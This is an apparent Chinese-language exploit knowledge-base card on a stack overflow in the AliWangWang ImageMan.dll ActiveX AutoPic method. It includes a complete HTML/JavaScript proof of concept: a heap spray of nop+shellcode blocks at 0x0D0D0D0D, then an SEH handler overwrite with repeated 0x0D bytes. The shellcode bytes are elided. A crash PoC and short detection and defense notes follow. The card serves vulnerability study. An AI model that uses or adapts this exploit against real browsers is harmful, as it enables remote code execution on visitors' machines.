---
id: binary-pwn-stack-win32-activex-autopic-seh-heapspray-0d0d0d0d
title: 阿里旺旺 ImageMan.dll AutoPic 栈溢出 SEH 覆盖利用：0x0D0D0D0D 堆喷，长串覆盖异常处理指针执行 shellcode
type: scenario
domain: binary
path: binary/pwn/stack
technique: activex-autopic-stack-overflow-seh-heapspray-0d0d0d0d
tags:
- pwn
- stack-overflow
- windows
- activex
- seh
- heap-spray
- mbsnbcpy
- com
- 0d0d0d0d
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1305
  verified_at: '2026-12-15T18:58:23+08:00'
  notes: 已对照原文与6张图核对：AutoPic 入口 1001AB7F、1001ABB4 取 [ebp+C] 宽串、1001AC1D lea edx,[ebp-208]/lea eax,[ebp-104]/call 1001C310 拷贝、1111 个 A 致 EIP=41414141、DispCallFunc call ecx 断点、exp（200 份 >=0x50000 nop+shellcode 堆喷 + 1001 组 %0D%0D%0D%0D 覆盖 SEH 到 0x0D0D0D0D）与弹计算器截图均一致（正文 0x10011CAC 为笔误，以图中 1001AC1D 为准）。与既有同漏洞卡 binary-pwn-stack-win32-activex-mbsnbcpy-pointer-diff-underflow 对比：同函数同 CLSID，但既有卡侧重 strrchr NULL 负长度根因且 exp 堆喷细节未给出，本卡给出 SEH 覆盖 + 0x0D0D0D0D 堆喷完整 exp 的另一条利用路线与 1111 A 复现，dedup 判 related(cosine 0.9325)，dedup_review 成立保留并列。原文仅给分析环境版本（AliIM2010_taobao 6.50.00C）未明确受影响版本，按 --clear 不设 affected_versions。无 sources 字段，无竞赛名称。未实测复现。
url: /docs/binary/pwn/stack/binary-pwn-stack-win32-activex-autopic-seh-heapspray-0d0d0d0d/
draft: false
kb_aliases:
- AutoPic SEH 覆盖
- ImageMan.dll SEH 利用
- 旺旺 ActiveX 0x0D0D0D0D
- 128D0E38-1FF4-47C3-B0F7-0BAF90F568BF
- AutoPic 堆喷 SEH
---

## 一句话结论

阿里旺旺 ImageMan.dll 的 ActiveX 方法 AutoPic（CLSID `128D0E38-1FF4-47C3-B0F7-0BAF90F568BF`）把传入宽字符串转多字节后，用 `call 0x1001C310` 的字符串拷贝复制到栈缓冲区前未校验长度，超长输入直接溢出栈并破坏栈上 SEH 异常处理结构；利用时先用 200 份 nop+shellcode 块做堆喷射，再传入 1001 次 `unescape("%0D%0D%0D%0D")`（0x0D 字节）让 SEH 处理函数指针被精确覆盖为 `0x0D0D0D0D`，异常分发跳到该堆喷地址后经 nop 滑板执行 shellcode（原文 exp 弹出计算器）。

## 原理

- 漏洞点：ImageMan.dll 的 AutoPic 入口 0x1001AB7F（OD 通过 OLEAUT32!DispCallFunc 的 `call ecx` 下断 F7 进入），在 0x1001ABB4 `mov ecx, dword ptr [ebp+C]` 取宽字符串参数，`WideCharToMultiByte` 转多字节后在栈上组织缓冲区，随后 0x1001AC1D 处 `lea edx,[ebp-208]`（源）/`lea eax,[ebp-104]`（目的）/`call 0x1001C310` 进行字符串拷贝——拷贝前未校验长度，超长字符串溢出栈缓冲区。
- 溢出后栈平衡被破坏程序进入异常处理流程；因字符串过长，栈上 SEH 异常处理结构（Next + 异常处理函数指针）被覆盖。原文用 1111 个 `A` 调 `AutoPic` 复现时 EIP=0x41414141、栈被 0x41 填满（OD 弹「内存地址 41414141 不可读」）。
- 利用（SEH 覆盖 + 堆喷射）：JS 堆喷 `nops=unescape('%u9090%u9090')`，把 nop 块扩成 ≥0x50000 的块并拼上 shellcode，200 份放进 `memory` 数组，使堆上固定地址 0x0D0D0D0D 落在 nop+shellcode 块内。
- 然后拼一个 1001 组 `unescape("%0D%0D%0D%0D")` 的超长字符串 `s` 调 `target.AutoPic(s,"defaultV")`：0x0D 字节溢出栈，把 SEH 异常处理函数指针精确覆盖为 `0x0D0D0D0D`；异常分发时跳到 0x0D0D0D0D，EIP 滑过堆喷的 nop 后执行 shellcode。
- 与返回地址直达路线不同之处：本卡走 SEH 记录覆盖（利用异常分发时的 handler 调用，而非直接覆写返回地址），落点为堆喷的 0x0D0D0D0D。

## 触发条件

- 安装存在漏洞的阿里旺旺（原文环境 AliIM2010_taobao 6.50.00C，ImageMan.dll 注册为 ActiveX 控件），IE 可加载该控件。
- 页面脚本能调用 `target.AutoPic` 并传入超长字符串（宽字符参数）。
- 32 位 Windows（原文 XP SP3）；exp 依赖堆喷占位 0x0D0D0D0D。

## 利用步骤

1. HTML 页面用 `<object classid="clsid:128D0E38-1FF4-47C3-B0F7-0BAF90F568BF" id="target">` 实例化控件。
2. 复现：`while (buffer.length < 1111) buffer += "A"; target.AutoPic(buffer, "defaultV");` → EIP=0x41414141。
3. 构造堆喷：`nops=unescape('%u9090%u9090')`，`headersize=20`，`slackspace=headersize+shellcode.length`，扩成 ≥0x50000 的 block，`memory` 数组 200 份 `block + shellcode`。
4. 构造 SEH 覆盖串：`s` 为 1001 组 `unescape("%0D%0D%0D%0D")`（共约 4004 个 0x0D 字符），`target.AutoPic(s, "defaultV")`。
5. 溢出触发异常，异常分发跳到被覆盖的 0x0D0D0D0D，堆喷 nop 滑板进入 shellcode 执行（原文结果：弹出计算器）。

## PoC

```html
<html>
<body>
<object classid="clsid:128D0E38-1FF4-47C3-B0F7-0BAF90F568BF" id="target"></object>
<script>
var shellcode = unescape('...'); // 32 位计算器 shellcode（原文给出完整字节串）
var nops = unescape('%u9090%u9090');
var headersize = 20;
var slackspace = headersize + shellcode.length;
while (nops.length < slackspace) nops += nops;
var fillblock = nops.substring(0, slackspace);
var block = nops.substring(0, nops.length - slackspace);
while (block.length + slackspace < 0x50000) block = block + block + fillblock;
var memory = new Array();
for (var counter = 0; counter < 200; counter++) memory[counter] = block + shellcode;
var s = '';
for (var counter = 0; counter <= 1000; counter++) s += unescape("%0D%0D%0D%0D");
target.AutoPic(s, "defaultV");
</script>
</body>
</html>
```

复现 PoC（1111 个 A 触发 EIP=0x41414141）：

```html
<object classid="clsid:128D0E38-1FF4-47C3-B0F7-0BAF90F568BF" id="target"></object>
<script>
var buffer = '';
while (buffer.length < 1111) buffer += "A";
target.AutoPic(buffer, "defaultV");
</script>
```

## 变体与关联

- 同漏洞的另一张卡 [[binary-pwn-stack-win32-activex-mbsnbcpy-pointer-diff-underflow]] 侧重根因（`strrchr` 未命中反斜杠→指针差负长度传给 `mbsnbcpy`）与 2068 个 A 的返回地址/ EIP 覆盖复现；本卡给出另一条利用路线：SEH 覆盖 + 0x0D0D0D0D 堆喷 + 完整 exp。
- 0x0D0D0D0D 是 0x0C0C0C0C 同类的 Win32 堆喷固定落点；同类「堆喷 + SEH 覆盖」见 [[binary-pwn-stack-win32-easy-file-sharing-seh-pop-pop-ret-jmp-nseh]]、[[binary-pwn-stack-cve-2008-0015-msvidctl-andbuff-readfile-seh-heapspray]] 等。

## 检测与防御

- 检测：IE 页面出现 `clsid:128D0E38-1FF4-47C3-B0F7-0BAF90F568BF` 或调用 `AutoPic`；页面大量生成 `%0D%0D`/0x0D 串与 `unescape` 堆喷块；崩溃报告中 EIP/SEH handler 为 0x41414141、0x0D0D0D0D 等可控模式。
- 防御：升级/移除存在漏洞的阿里旺旺 ActiveX 控件（kill-bit）、禁用 IE 的 ActiveX、开启 DEP/SEHOP 等缓解；开发者侧对拷贝长度校验（源串长度与目标缓冲区大小）。
